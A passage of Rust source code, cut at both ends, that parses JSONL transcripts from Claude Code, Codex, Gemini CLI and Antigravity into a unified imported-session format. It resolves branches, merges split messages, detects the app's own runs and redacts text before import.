    let has_name = name.as_ref().is_some_and(|name| !name.is_empty());
    let is_unnamed = name.is_some() && !has_name;
    // What it is called without the name may stand before this part.
    if !(is_named || is_titled) || (is_cut && is_unnamed) {
        session.title.clear();
    }
    let is_unsure = is_cut && !has_name && !session.title.is_empty();
    Ok(Some(ClaudeEnd {
        session,
        has_loose_branch,
        unsure_title: is_unsure.then_some(before),
    })
    .filter(|end| !end.session.turns.is_empty()))
}

/// Number of JSONL files in the sibling `<session-uuid>/subagents/` directory, if present.
fn claude_subagent_files(path: &Path) -> usize {
    let (Some(parent), Some(stem)) = (path.parent(), path.file_stem()) else {
        return 0;
    };
    count_jsonl_files(&parent.join(stem).join("subagents"))
}

fn is_jsonl(name: &std::ffi::OsStr) -> bool {
    Path::new(name)
        .extension()
        .is_some_and(|end| end == "jsonl")
}

fn count_jsonl_files(dir: &Path) -> usize {
    let entries = std::fs::read_dir(dir).into_iter().flatten().flatten();
    entries.filter(|e| is_jsonl(&e.file_name())).count()
}

/// What reading the parent folder told, so that no file has to be asked. A link says only that it
/// is one.
fn is_folder(entry: &std::fs::DirEntry) -> bool {
    entry
        .file_type()
        .is_ok_and(|kind| kind.is_dir() || (kind.is_symlink() && entry.path().is_dir()))
}

/// Parses Claude Code JSONL `raw` content. No file is touched: `path` only provides the name, so
/// uploaded payloads can be parsed without ever being written to a temp file.
fn parse_claude_code_jsonl_str(path: &Path, raw: &str) -> Result<Option<ImportedAgentSession>> {
    let rows = claude_rows::read(raw.as_bytes(), MAX_TRANSCRIPT_BYTES)?;
    Ok(Some(claude_code_session(path, rows, false)).filter(is_new_conversation))
}

/// The session in the rows of a Claude Code transcript. `path` provides naming metadata; the
/// filesystem is touched (sibling `subagents/` directory, parent folder name) only when `from_disk`
/// is set.
///
/// Real Claude Code transcripts contain far more than the conversation: `isMeta` rows
/// (injected reminders), `isSidechain` rows (sub-agent chatter), slash-command plumbing,
/// compaction summaries, `tool_result` echoes, and one assistant API response spread over
/// several rows sharing a `message.id`. Only the visible conversation is imported; abandoned
/// branches of the `parentUuid` tree (rewound / edited prompts) are dropped. What the person
/// writes while Claude works is no `user` row but an attachment, see [`queued_prompt`].
fn claude_code_session(
    path: &Path,
    Rows { rows, bad_lines }: Rows,
    from_disk: bool,
) -> ImportedAgentSession {
    let stem = path
        .file_stem()
        .and_then(|s| s.to_str())
        .unwrap_or("claude-session")
        .to_string();

    let subagent_count = if from_disk {
        claude_subagent_files(path)
    } else {
        0
    };

    let mut folder = path
        .parent()
        .filter(|_| from_disk)
        .and_then(|p| p.file_name())
        .and_then(|s| s.to_str())
        .map(decode_claude_project_slug)
        .unwrap_or_else(|| "claude-project".to_string());

    // Claude Code can write rows once more after a compaction, with the same names. The first ones count.
    let mut row_of: HashMap<&str, usize> = HashMap::new();
    for (at, row) in rows.iter().enumerate() {
        if let Some(uuid) = row.get("uuid").and_then(Value::as_str) {
            row_of.entry(uuid).or_insert(at);
        }
    }
    let is_repeated = |at: usize, row: &Value| {
        let uuid = row.get("uuid").and_then(Value::as_str);
        uuid.is_some_and(|uuid| row_of[uuid] != at)
    };

    // parentUuid tree: find the active branch (leaf -> root) and drop rows that hang off it on
    // a side branch which the person left, also when that was before a compaction. Rows whose
    // ancestry is disconnected from the active branch are kept.
    let mut parent_of: HashMap<&str, Option<&str>> = HashMap::new();
    let mut compactions = Vec::new();
    for (at, row) in rows.iter().enumerate() {
        let named = |field: &str| row.get(field).and_then(Value::as_str);
        let Some(uuid) = named("uuid").filter(|_| !is_repeated(at, row)) else {
            continue;
        };
        let parent = named("parentUuid");
        parent_of.insert(uuid, parent);
        // After a compaction only this name says from where the chat goes on.
        if let (None, Some(parent)) = (parent, named("logicalParentUuid")) {
            compactions.push((uuid, parent));
        }
    }
    let mut last = None;
    for (uuid, parent) in compactions {
        // A second one can name a row far too early. All that was said since the one before it would
        // seem to be taken back, so its row must come after that one.
        let mut next = Some(parent);
        let mut steps = 0;
        while next.is_some() && next != last && steps <= parent_of.len() {
            next = next.and_then(|row| parent_of.get(row).copied().flatten());
            steps += 1;
        }
        if next == last {
            parent_of.insert(uuid, Some(parent));
        }
        last = Some(uuid);
    }
    let leaf = rows
        .iter()
        .enumerate()
        .rev()
        .filter(|(at, r)| {
            let is_message = matches!(
                r.get("type").and_then(Value::as_str),
                Some("user" | "assistant")
            );
            (is_message || queued_prompt(r).is_some())
                && r.get("isSidechain").and_then(Value::as_bool) != Some(true)
                && !is_repeated(*at, r)
        })
        .find_map(|(_, r)| r.get("uuid").and_then(Value::as_str));
    let before = |uuid: &str| {
        let parent = parent_of.get(uuid).copied().flatten();
        parent.filter(|parent| parent_of.contains_key(parent))
    };
    // The rows of the active branch, and the one with which the person went on from there.
    let mut active: HashMap<&str, Option<usize>> = HashMap::new();
    let mut went_on = None;
    let mut next = leaf;
    while let Some(uuid) = next.filter(|uuid| !active.contains_key(uuid)) {
        active.insert(uuid, went_on);
        let at = row_of[uuid];
        if let Some(begins) = claude_rows::begins_turn(&rows[at]) {
            went_on = begins.then_some(at);
        }
        next = before(uuid);
    }
    // Rows beside the active branch: where they leave it.
    let mut fork_of: HashMap<&str, Option<&str>> = HashMap::new();
    let mut is_taken_back = |uuid: &str| -> bool {
        let Some((&uuid, &at)) = row_of.get_key_value(uuid) else {
            return false;
        };
        let mut chain: Vec<&str> = Vec::new();
        let mut fork = None;
        let mut next = Some(uuid);
        while let Some(cur) = next.filter(|_| chain.len() < 100_000) {
            if active.contains_key(cur) {
                fork = Some(cur);
                break;
            }
            if let Some(known) = fork_of.get(cur) {
                fork = *known;
                break;
            }
            chain.push(cur);
            next = before(cur);
        }
        if chain.is_empty() {
            return false;
        }
        fork_of.extend(chain.into_iter().map(|one| (one, fork)));
        // Tools that ran side by side leave such rows too, and so does an answer that is written a
        // moment late. It was taken back only if the person said something else from there, later.
        let Some(prompt) = fork.and_then(|fork| active[fork]) else {
            return false;
        };
        let time = |at: usize| rows[at].get("timestamp").and_then(Value::as_str);
        let is_later = time(at)
            .zip(time(prompt))
            .is_some_and(|(at, prompt)| at > prompt);
        at < prompt && !is_later
    };

    let mut first_session_id: Option<String> = None;
    let mut working_dir: Option<String> = None;
    let mut own_title: Option<String> = None;
    let mut original_title: Option<String> = None;
    let mut ai_title: Option<String> = None;
    let mut summary_title: Option<String> = None;
    let mut remote = false;
    let mut remote_ids: Vec<String> = Vec::new();
    let mut touched_files = BTreeSet::new();
    let mut items: Vec<ClaudeItem> = Vec::new();
    let mut by_message_id: HashMap<String, usize> = HashMap::new();
    // A slash command is a message only if Claude answers it: the program itself does `/model`.
    let mut command: Option<ClaudeItem> = None;

    for (at, val) in rows.iter().enumerate() {
        if is_repeated(at, val) {
            continue;
        }
        if first_session_id.is_none() {
            if let Some(sid) = val.get("sessionId").and_then(Value::as_str) {
                if !sid.is_empty() {
                    first_session_id = Some(sid.to_string());
                }
            }
        }
        if working_dir.is_none() {
            if let Some(cwd) = val.get("cwd").and_then(Value::as_str) {
                if !cwd.is_empty() {
                    working_dir = Some(cwd.to_string());
                    if let Some(base) = last_path_segment(cwd) {
                        folder = base;
                    }
                }
            }
        }

        let queued = queued_prompt(val);
        let entry_type = match queued {
            Some(_) => "user",
            None => val.get("type").and_then(Value::as_str).unwrap_or(""),
        };
        match entry_type {
            // The name that the person or the Claude app gave it. A copied session also has that of
            // the original.
            "custom-title" => {
                let text = |k: &str| val.get(k).and_then(Value::as_str);
                let title = text("customTitle").unwrap_or_default().trim();
                let title: String = title.chars().take(80).collect();
                if text("sessionId") == Some(stem.as_str()) {
                    own_title = Some(title);
                } else {
                    original_title = Some(title);
                }
                continue;
            }
            "ai-title" => {
                // Field name not verified against a real file: accept the plausible spellings.
                if let Some(t) = ["aiTitle", "ai_title", "title"]
                    .iter()
                    .find_map(|k| val.get(*k).and_then(Value::as_str))
                    .map(str::trim)
                    .filter(|t| !t.is_empty())
                {
                    ai_title = Some(t.chars().take(80).collect());
                }
                continue;
            }
            "summary" => {
                if let Some(t) = val
                    .get("summary")
                    .and_then(Value::as_str)
                    .map(str::trim)
                    .filter(|t| !t.is_empty())
                {
                    summary_title = Some(t.chars().take(80).collect());
                }
                continue;
            }
            // Claude's own note about its remote access. In a copied session the rows of the
            // original are there too, and an empty id means that the access ended.
            "bridge-session" => {
                let text = |k: &str| val.get(k).and_then(Value::as_str);
                let own = text("sessionId") == Some(stem.as_str());
                if let Some(id) = text("bridgeSessionId").filter(|id| own && !id.is_empty()) {
                    remote = true;
                    add_remote_ids(&mut remote_ids, bare_id(id).map(ToString::to_string));
                }
                continue;
            }
            "user" | "assistant" => {}
            _ => continue,
        }
        let flag = |k: &&str| val.get(*k).and_then(Value::as_bool) == Some(true);
        if claude_rows::HIDDEN.iter().any(flag) {
            continue;
        }
        let uuid = val.get("uuid").and_then(Value::as_str);
        if uuid.is_some_and(&mut is_taken_back) {
            continue;
        }

        let timestamp = val
            .get("timestamp")
            .and_then(Value::as_str)
            .map(ToString::to_string);
        let msg = val.get("message").unwrap_or(val);
        let model = msg
            .get("model")
            .and_then(Value::as_str)
            .filter(|m| !m.starts_with('<'))
            .map(ToString::to_string);
        let mut text_parts = Vec::new();
        let mut tools = Vec::new();

        let content = queued.or_else(|| msg.get("content"));
        if entry_type == "user" {
            let first = content.and_then(|content| match content {
                Value::Array(parts) => parts.iter().find_map(|part| part["text"].as_str()),
                content => content.as_str(),
            });
            if let Some(text) = first {
                command = slash_command(text).map(|line| ClaudeItem {
                    role: "user",
                    text: vec![redact_sensitive_text(&line)],
                    tools: Vec::new(),
                    model: None,
                    timestamp: timestamp.clone(),
                    key: uuid.map(|u| format!("cc:{u}")),
                });
            }
        }
        if let Some(s) = content.and_then(Value::as_str) {
            if !(entry_type == "user" && is_claude_plumbing(s)) {
                text_parts.push(redact_sensitive_text(s));
            }
        } else if let Some(arr) = content.and_then(Value::as_array) {
            for item in arr {
                match item.get("type").and_then(Value::as_str) {
                    Some("text") => {
                        if let Some(t) = item.get("text").and_then(Value::as_str) {
                            if !(entry_type == "user" && is_claude_plumbing(t)) {
                                text_parts.push(redact_sensitive_text(t));
                            }
                        }
                    }
                    Some("tool_use") if entry_type == "assistant" => {
                        let name = item.get("name").and_then(Value::as_str).unwrap_or("tool");
                        tools.push(name.to_string());
                        if let Some(fp) = item.get("input").and_then(|inp| {
                            inp.get("file_path")
                                .or_else(|| inp.get("path"))
                                .and_then(Value::as_str)
                        }) {
                            touched_files.insert(fp.to_string());
                        }
                    }
                    // `thinking`, `tool_result`, images: not part of the visible conversation.
                    _ => {}
                }
            }
        }
        let text_parts: Vec<String> = text_parts
            .into_iter()
            .map(|t| t.trim().to_string())
            .filter(|t| !t.is_empty())
            .collect();
        if text_parts.is_empty() && tools.is_empty() {
            continue;
        }

        if entry_type == "assistant" {
            items.extend(command.take());
            let msg_id = msg
                .get("id")
                .and_then(Value::as_str)
                .filter(|s| !s.is_empty());
            if let Some(id) = msg_id {
                if let Some(&idx) = by_message_id.get(id) {
                    let item = &mut items[idx];
                    item.text.extend(text_parts);
                    item.tools.extend(tools);
                    if item.model.is_none() {
                        item.model = model;
                    }
                    continue;
                }
                by_message_id.insert(id.to_string(), items.len());
            }
            items.push(ClaudeItem {
                role: "assistant",
                text: text_parts,
                tools,
                model,
                timestamp,
                key: msg_id.or(uuid).map(|id| format!("cc:{id}")),
            });
        } else {
            items.push(ClaudeItem {
                role: "user",
                text: text_parts,
                tools: Vec::new(),
                model: None,
                timestamp,
                key: uuid.map(|u| format!("cc:{u}")),
            });
        }
    }

    // Second pass: tool-only assistant responses are folded into the next assistant answer
    // (a "Tools run" bubble remains only when no answer follows before the next user prompt).
    let mut turns: Vec<ImportedTurn> = Vec::new();
    let mut pending_tools: Vec<String> = Vec::new();
    let mut pending_meta: Option<(Option<String>, Option<String>, Option<String>)> = None;
    fn flush(
        turns: &mut Vec<ImportedTurn>,
        pending_tools: &mut Vec<String>,
        pending_meta: &mut Option<(Option<String>, Option<String>, Option<String>)>,
    ) {
        if pending_tools.is_empty() {
            return;
        }
        let tools = dedup_keep_order(std::mem::take(pending_tools));
        let (model, ts, key) = pending_meta.take().unwrap_or((None, None, None));
        turns.push(ImportedTurn {
            role: "assistant".to_string(),
            content: format!("Tools run: {}", tools.join(", ")),
            model_hint: model,
            tool_actions: tools,
            timestamp: ts,
            key: key.map(|k| format!("{k}:tools")),
        });
    }
    for item in items {
        let content = item.text.join("\n\n");
        if item.role == "user" {
            flush(&mut turns, &mut pending_tools, &mut pending_meta);
            turns.push(ImportedTurn {
                role: "user".to_string(),
                content,
                model_hint: None,
                tool_actions: Vec::new(),
                timestamp: item.timestamp,
                key: item.key,
            });
        } else if content.is_empty() {
            if pending_meta.is_none() {
                pending_meta = Some((item.model, item.timestamp, item.key));
            }
            pending_tools.extend(item.tools);
        } else {
            let mut tools = std::mem::take(&mut pending_tools);
            pending_meta = None;
            tools.extend(item.tools);
            turns.push(ImportedTurn {
                role: "assistant".to_string(),
                content,
                model_hint: item.model,
                tool_actions: dedup_keep_order(tools),
                timestamp: item.timestamp,
                key: item.key,
            });
        }
    }
    flush(&mut turns, &mut pending_tools, &mut pending_meta);

    // The file name is the session id `claude --resume` wants; `sessionId` values inside a file
    // can belong to the session it was resumed/forked from.
    let session_id = if from_disk && looks_like_uuid(&stem) {
        stem
    } else {
        first_session_id.unwrap_or(stem)
    };
    let is_set = |title: &String| !title.is_empty();
    let title = own_title
        .or(original_title)
        .filter(is_set)
        .or(ai_title)
        .or(summary_title)
        .or_else(|| {
            turns
                .iter()
                .find(|t| t.role == "user")
                .map(|t| title_from_text(&t.content))
                .filter(|t| !t.is_empty())
        })
        .unwrap_or_else(|| "Claude Code session".to_string());

    ImportedAgentSession {
        source: ExternalAgentSource::ClaudeCode,
        resume_cmd: is_safe_resume_id(&session_id).then(|| format!("claude --resume {session_id}")),
        external_session_id: session_id,
        folder,
        working_dir,
        title,
        subagent_count,
        touched_files: touched_files.into_iter().collect(),
        turns,
        transcript_path: path.to_string_lossy().to_string(),
        bad_lines,
        remote,
        remote_ids,
    }
}

/// Mirk's own `codex exec` / `gemini -p` runs (with prior turns) start with this preamble; the
/// CLI's own session record of such a run must not come back as a separate chat.
pub const MIRK_CONTEXT_PROMPT_MARKER: &str =
    "Below are the previous conversation turns in this project.";

/// First line of a prompt Mirk sends to a CLI that keeps its own record of the run.
pub const MIRK_PROMPT_TAG: &str = "[Sent from Mirk]";

/// Whether a CLI session was started by Mirk itself (a chat turn, a relay step or a Judge review).
/// Its content already is in the Mirk chat, so importing it would show it twice.
fn is_mirk_run(first_user_text: &str) -> bool {
    [
        MIRK_PROMPT_TAG,
        MIRK_CONTEXT_PROMPT_MARKER,
        "[MIRK SEAMLESS MULTI-AGENT",
        "You are Mirk's read-only Arbiter",
    ]
    .iter()
    .any(|marker| first_user_text.trim_start().starts_with(marker))
}

/// A run of Mirk that is no chat, such as one of the Judge.
pub(crate) fn is_run_outside_chats(first_user_text: &str) -> bool {
    is_mirk_run(first_user_text) && !first_user_text.starts_with(MIRK_CONTEXT_PREFIX)
}

/// Instructions, the environment and other notes for the model that Codex records as ordinary user
/// messages.
const CODEX_BOILERPLATE_PREFIXES: &[&str] = &[
    "<environment_context>",
    "<user_instructions>",
    "<permissions instructions>",
    "<permissions_instructions>",
    "<collaboration_mode>",
    "<INSTRUCTIONS>",
    "# AGENTS.md instructions",
    "<turn_aborted>",
    "<skill>",
    "<user_shell_command>",
    "<subagent_notification>",
];

fn is_codex_boilerplate(text: &str) -> bool {
    let t = text.trim_start();
    CODEX_BOILERPLATE_PREFIXES.iter().any(|p| t.starts_with(p))
}

/// Codex puts one before and one after each picture of a message, as parts of the text.
fn is_codex_picture_tag(part: &str) -> bool {
    let part = part.trim();
    part == "</image>"
        || part
            .strip_prefix("<image")
            .and_then(|rest| rest.strip_suffix('>'))
            .is_some_and(|name| name.is_empty() || (name.starts_with(' ') && !name.contains('<')))
}

/// Whether Codex noted this event as an item of the conversation too. The item can have more parts,
/// and between them other spaces.
fn has_codex_event(turns: &[ImportedTurn], event: &ImportedTurn) -> bool {
    let bare = |text: &str| text.split_whitespace().collect::<String>();
    let said = bare(&event.content);
    let mut same_role = turns.iter().rev().filter(|t| t.role == event.role);
    let last = same_role.next();
    last.is_some_and(|t| bare(&t.content).contains(&said))
        || same_role.any(|t| bare(&t.content) == said)
}

/// The Gemini CLI begins every session with a message of its own that tells the model where it runs.
fn is_gemini_context(text: &str) -> bool {
    let text = text.trim();
    text.starts_with("<session_context>") && text.ends_with("</session_context>")
}

/// Parses an Antigravity or Codex / Gemini JSONL transcript file into a unified `ImportedAgentSession`.
/// `Ok(None)`: it holds no conversation of a person.
pub fn parse_generic_agent_jsonl_file(
    path: &Path,
    source: ExternalAgentSource,
    default_folder: &str,
) -> Result<Option<ImportedAgentSession>> {
    let raw = read_transcript_lossy(path)
        .with_context(|| format!("Failed reading {:?} transcript {:?}", source, path))?;
    match parse_generic_agent_jsonl_from(path, &raw, source, default_folder, true) {
        Ok(Some(mut session)) if source == ExternalAgentSource::Antigravity => {
            session.use_folder(antigravity_chat_of(path).folder);
            Ok(Some(session))
        }
        Err(err) if err.is::<SubagentTranscript>() => Ok(None),
        read => read,
    }
}

/// The transcript is that of a helper that an agent started, no conversation with a person.
#[derive(Debug, thiserror::Error)]
#[error("this transcript belongs to a subagent")]
struct SubagentTranscript;

fn extract_patch_file_paths(text: &str, out: &mut BTreeSet<String>) {
    for line in text.lines() {
        let t = line.trim();
        for prefix in [
            "*** Update File: ",
            "*** Add File: ",
            "*** Delete File: ",
            "*** Move to: ",
        ] {
            if let Some(rest) = t.strip_prefix(prefix) {
                let p = rest.trim();
                if !p.is_empty() {
                    out.insert(p.to_string());
                }
            }
        }
    }
}

fn extract_tool_paths_from_json(val: &Value, out: &mut BTreeSet<String>) {
    match val {
        Value::Object(map) => {
            for k in ["file_path", "path", "target_file", "filepath", "filename"] {
                if let Some(s) = map.get(k).and_then(Value::as_str).map(str::trim) {
                    if !s.is_empty() && !s.starts_with("http://") && !s.starts_with("https://") {
                        out.insert(s.to_string());
                    }
                }
            }
            for k in ["patch", "diff", "input", "cmd", "command"] {
                if let Some(s) = map.get(k).and_then(Value::as_str) {
                    extract_patch_file_paths(s, out);
                }
            }
        }
        Value::String(s) => {
            extract_patch_file_paths(s, out);
            if s.trim_start().starts_with('{') {
                if let Ok(parsed) = serde_json::from_str::<Value>(s) {
                    extract_tool_paths_from_json(&parsed, out);
                }
            }
        }
        _ => {}
    }
}

/// Whether another device began a Codex session, by the name that Codex notes for the program
/// which did.
pub(crate) fn is_remote_codex_originator(name: &str) -> bool {
    matches!(
        name,
        "codex_work_mobile" | "codex_chatgpt_ios_remote" | "codex_chatgpt_android_remote"
    )
}

/// Like [`parse_generic_agent_jsonl_from`], for text that is not from a file: `path` only names it.
fn parse_generic_agent_jsonl_str(
    path: &Path,
    raw: &str,
    source: ExternalAgentSource,
    default_folder: &str,
) -> Result<Option<ImportedAgentSession>> {
    parse_generic_agent_jsonl_from(path, raw, source, default_folder, false)
}

/// What Antigravity calls a chat: the folder around `.system_generated/logs/transcript.jsonl`.
fn antigravity_chat_id(path: &Path) -> Option<&str> {
    path.ancestors().nth(3)?.file_name()?.to_str()
}

/// Reads the transcripts that Antigravity writes since its version 1.6: one row for every step.
/// `None`: the text has another form.
///
/// Only what the person asked and what the model answered are messages. The other rows are the
/// output of tools, errors, and notes of the program to the model.
fn antigravity_session(
    path: &Path,
    raw: &str,
    default_folder: &str,
    from_disk: bool,
) -> Option<Result<Option<ImportedAgentSession>>> {
    let mut bad_lines = 0usize;
    let mut rows: Vec<Value> = Vec::new();
    for line in raw.lines().filter(|l| !l.trim().is_empty()) {
        match serde_json::from_str::<Value>(line) {
            Ok(row) => rows.push(row),
            Err(_) => bad_lines += 1,
        }
    }
    fn text<'a>(row: &'a Value, field: &str) -> &'a str {
        row.get(field).and_then(Value::as_str).unwrap_or("")
    }
    let step = |row: &Value| row.get("step_index").and_then(Value::as_u64);
    let is = |row: &Value, kind: &str| step(row).is_some() && text(row, "type") == kind;
    let is_step = |row: &Value| step(row).is_some() && !text(row, "type").is_empty();
    if !rows.iter().any(is_step) {
        return None;
    }
    let Some(first_input) = rows.iter().find(|row| is(row, "USER_INPUT")) else {
        // A damaged line may have been the question of the person.
        return Some(match bad_lines {
            0 => Err(SubagentTranscript.into()),
            _ => Ok(None),
        });
    };

    let session_id = match antigravity_chat_id(path) {
        Some(id) => id.to_string(),
        // Every uploaded transcript has the same name: tell them apart by how they begin.
        None => {
            let first = format!(
                "{} {}",
                text(first_input, "created_at"),
                first_input["content"]
            );
            let digest = hex::encode(sha2::Sha256::digest(first.as_bytes()));
            format!("transcript-{}", &digest[..24])
        }
    };

    // Long texts are cut in the middle here. A second file beside this one has them whole.
    let is_cut = |row: &&Value| {
        let cut = row.get("truncated_fields").and_then(Value::as_array);
        (is(row, "USER_INPUT") || is(row, "PLANNER_RESPONSE"))
            && cut.is_some_and(|fields| fields.iter().any(|field| field == "content"))
    };
    let cut: HashSet<u64> = rows.iter().filter(is_cut).filter_map(step).collect();
    let whole = match from_disk && !cut.is_empty() {
        true => antigravity_whole_texts(&path.with_file_name("transcript_full.jsonl"), &cut),
        false => HashMap::new(),
    };

    let key = |step: u64| format!("antigravity:{session_id}:{step}");
    let mut turns: Vec<ImportedTurn> = Vec::new();
    let mut touched_files = BTreeSet::new();
    let mut subagent_count = 0usize;
    // Tools that ran since the last message, with the first row of them. They belong to the answer
    // that follows, as with Claude Code.
    let mut tools: Vec<String> = Vec::new();
    let mut first_tool: Option<(&Value, u64)> = None;
    let only_tools = |tools: Vec<String>, first: Option<(&Value, u64)>| {
        let (row, step) = first?;
        let tools = dedup_keep_order(tools);
        Some(ImportedTurn {
            role: "assistant".to_string(),
            content: format!("Tools run: {}", tools.join(", ")),
            model_hint: some_text(row, "model"),
            tool_actions: tools,
            timestamp: some_text(row, "created_at"),
            key: Some(format!("{}:tools", key(step))),
        })
    };
    fn some_text(row: &Value, field: &str) -> Option<String> {
        let text = row.get(field).and_then(Value::as_str);
        text.filter(|t| !t.is_empty()).map(ToString::to_string)
    }

    for row in &rows {
        let Some(step) = step(row) else {
            // A line that Mirk itself puts in front has the older form.
            if text(row, "role") == "user" && !text(row, "content").is_empty() {
                turns.push(ImportedTurn {
                    role: "user".to_string(),
                    content: redact_sensitive_text(text(row, "content")),
                    model_hint: None,
                    tool_actions: Vec::new(),
                    timestamp: None,
                    key: some_text(row, "id").map(|id| format!("antigravity:{id}")),
                });
            }
            continue;
        };
        let content = whole
            .get(&step)
            .map_or_else(|| text(row, "content"), String::as_str);
        match text(row, "type") {
            "USER_INPUT" => {
                turns.extend(only_tools(std::mem::take(&mut tools), first_tool.take()));
                let mut content = redact_sensitive_text(&antigravity_request(content));
                if content.is_empty() {
                    content = attachments_line(row);
                }
                if !content.is_empty() {
                    turns.push(ImportedTurn {
                        role: "user".to_string(),
                        content,
                        model_hint: None,
                        tool_actions: Vec::new(),
                        timestamp: some_text(row, "created_at"),
                        key: Some(key(step)),
                    });
                }
            }
            "PLANNER_RESPONSE" => {
                let calls = row.get("tool_calls").and_then(Value::as_array);
                for call in calls.into_iter().flatten() {
                    let name = some_text(call, "name").unwrap_or_else(|| "tool".to_string());
                    subagent_count += usize::from(name == "invoke_subagent");
                    tools.push(name);
                    first_tool.get_or_insert((row, step));
                    // Every argument is JSON again. A path that was cut is none.
                    let path = call.get("args").map_or("", |args| text(args, "Path"));
                    if let Ok(path) = serde_json::from_str::<String>(path) {
                        if !path.is_empty() && !path.contains("<truncated") {
                            touched_files.insert(path);
                        }
                    }
                }
                let content = redact_sensitive_text(content.trim());
                if !content.is_empty() {
                    first_tool = None;
                    turns.push(ImportedTurn {
                        role: "assistant".to_string(),
                        content,
                        model_hint: some_text(row, "model"),
                        tool_actions: dedup_keep_order(std::mem::take(&mut tools)),
                        timestamp: some_text(row, "created_at"),
                        key: Some(key(step)),
                    });
                }
            }
            _ => {}
        }
    }
    turns.extend(only_tools(tools, first_tool));

    let mut asked = turns.iter().filter(|t| t.role == "user").peekable();
    if asked.peek().is_none_or(|first| is_mirk_run(&first.content)) {
        return Some(Ok(None));
    }
    let title = asked
        .map(|t| title_from_text(&t.content))
        // A picture alone says nothing about the chat.
        .find(|title| !title.is_empty() && !ATTACHMENTS.contains(&title.as_str()))
        .unwrap_or_else(|| "Antigravity session".to_string());
    Some(Ok(Some(ImportedAgentSession {
        source: ExternalAgentSource::Antigravity,
        external_session_id: session_id,
        folder: default_folder.to_string(),
        working_dir: None,
        title,
        resume_cmd: None,
        subagent_count,
        touched_files: touched_files.into_iter().collect(),
        turns,
        transcript_path: path.to_string_lossy().to_string(),
        bad_lines,
        remote: false,
        remote_ids: Vec::new(),
    })))
}

/// The uncut texts of these steps. Empty when the file cannot be read: the cut ones stay then.
fn antigravity_whole_texts(path: &Path, steps: &HashSet<u64>) -> HashMap<u64, String> {
    let raw = read_transcript_lossy(path).unwrap_or_default();
    let rows = raw
        .lines()
        .filter_map(|line| serde_json::from_str::<Value>(line).ok());
    rows.filter_map(|row| {
        let step = row.get("step_index")?.as_u64()?;
        let text = row.get("content")?.as_str()?;
        steps.contains(&step).then(|| (step, text.to_string()))
    })
    .collect()
}

/// What the person wrote. Antigravity puts it between tags; a remark on one of its documents stands
/// before them. The blocks that follow (time, open files, changed settings) are its own.
fn antigravity_request(content: &str) -> String {
    const OPEN: &str = "<USER_REQUEST>";
    let Some((before, rest)) = content.split_once(OPEN) else {
        return content.trim().to_string();
    };
    // The last one: the person can have written about these tags. Without any the end was cut off.
    let end = rest
        .rfind("</USER_REQUEST>")
        .or_else(|| rest.find("<ADDITIONAL_METADATA>"));
    let request = rest[..end.unwrap_or(rest.len())].trim();
    let before = Some(before.trim()).filter(|text| !text.starts_with('<'));
    let parts = [before.unwrap_or(""), request];
    let parts = parts.into_iter().filter(|part| !part.is_empty());
    parts.collect::<Vec<_>>().join("\n\n")
}

const ATTACHMENTS: [&str; 3] = ["[Image]", "[Audio]", "[File]"];

/// Stands for a message without words, so that its answer does not seem to come from nowhere.
fn attachments_line(row: &Value) -> String {
    let files = row.get("media").and_then(Value::as_array);
    let files = files.into_iter().flatten().map(|file| {
        let kind = file.get("mime_type").and_then(Value::as_str).unwrap_or("");
        match kind.split('/').next() {
            Some("image") => ATTACHMENTS[0],
            Some("audio") => ATTACHMENTS[1],
            _ => ATTACHMENTS[2],
        }
    });
    files.collect::<Vec<_>>().join("\n")
}

/// `from_disk`: other files may be read too, those beside `path`.
fn parse_generic_agent_jsonl_from(
    path: &Path,
    raw: &str,
    source: ExternalAgentSource,
    default_folder: &str,
    from_disk: bool,
) -> Result<Option<ImportedAgentSession>> {
    if source == ExternalAgentSource::Antigravity {
        if let Some(read) = antigravity_session(path, raw, default_folder, from_disk) {
            return read;
        }
    }
    let mut session_id = path
        .file_stem()
        .and_then(|s| s.to_str())
        .unwrap_or("ext-session")
        .to_string();
    if session_id == "transcript" {
        if let Some(id) = antigravity_chat_id(path) {
            session_id = id.to_string();
        }
    }

    let mut folder = default_folder.to_string();
    let mut working_dir: Option<String> = None;
    let mut current_model: Option<String> = None;
    let mut turns = Vec::new();
    let mut event_turns: Vec<ImportedTurn> = Vec::new();
    let mut pending_tools: Vec<String> = Vec::new();
    let mut touched_files = BTreeSet::new();
    let mut subagent_count = 0usize;
    let mut bad_lines = 0usize;
    let mut meta_id_seen = false;
    // Messages with the same text and pictures so far, by their hash.
    let mut with_pictures = HashMap::new();
    let mut remote = None;
    let mut session_start: Option<String> = None;

    for line in raw.lines().filter(|l| !l.trim().is_empty()) {
        let Ok(val) = serde_json::from_str::<Value>(line) else {
            bad_lines += 1;
            continue;
        };

        let outer_type = val.get("type").and_then(Value::as_str).unwrap_or("");
        let inner = val.get("payload").unwrap_or(&val);

        if outer_type == "session_meta" {
            // The session's own entry comes first; a copy also has that of the original.
            if meta_id_seen {
                continue;
            }
            let is_codex = source == ExternalAgentSource::CodexCli;
            if is_codex && inner["source"].get("subagent").is_some() {
                return Err(SubagentTranscript.into());
            }
            remote.get_or_insert_with(|| {
                is_codex
                    && inner
                        .get("originator")
                        .and_then(Value::as_str)
                        .is_some_and(is_remote_codex_originator)
            });
            if let Some(sid) = inner
                .get("id")
                .or_else(|| val.get("sessionId"))
                .and_then(Value::as_str)
                .filter(|s| !s.is_empty())
            {
                session_id = sid.to_string();
                meta_id_seen = true;
            }
            if let Some(m) = inner
                .get("model")
                .or_else(|| inner.get("model_provider"))
                .and_then(Value::as_str)
                .filter(|s| !s.is_empty())
            {
                current_model = Some(m.to_string());
            }
        } else if outer_type == "turn_context" {
            if let Some(m) = inner
                .get("model")
                .and_then(Value::as_str)
                .filter(|s| !s.is_empty())
            {
                current_model = Some(m.to_string());
            }
        } else if !meta_id_seen
            && val.get("type").is_none()
            && val.get("role").is_none()
            && val.get("record_type").is_none()
        {
            // Older Codex rollouts open with a bare `{"id": "...", "timestamp": "..."}` line:
            // that id (not the date-based file name) identifies the session.
            if let Some(sid) = val
                .get("id")
                .and_then(Value::as_str)
                .filter(|s| !s.is_empty() && is_safe_resume_id(s))
            {
                session_id = sid.to_string();
                meta_id_seen = true;
            }
        }
        if session_start.is_none() {
            session_start = val
                .get("timestamp")
                .or_else(|| inner.get("timestamp"))
                .and_then(Value::as_str)
                .map(ToString::to_string);
        }

        if let Some(cwd) = inner
            .get("cwd")
            .or_else(|| val.get("cwd"))
            .or_else(|| val.get("workspace"))
            .and_then(Value::as_str)
        {
            if !cwd.is_empty() {
                working_dir = Some(cwd.to_string());
                if let Some(base) = last_path_segment(cwd) {
                    folder = base;
                }
            }
        }

        let line_ts = val
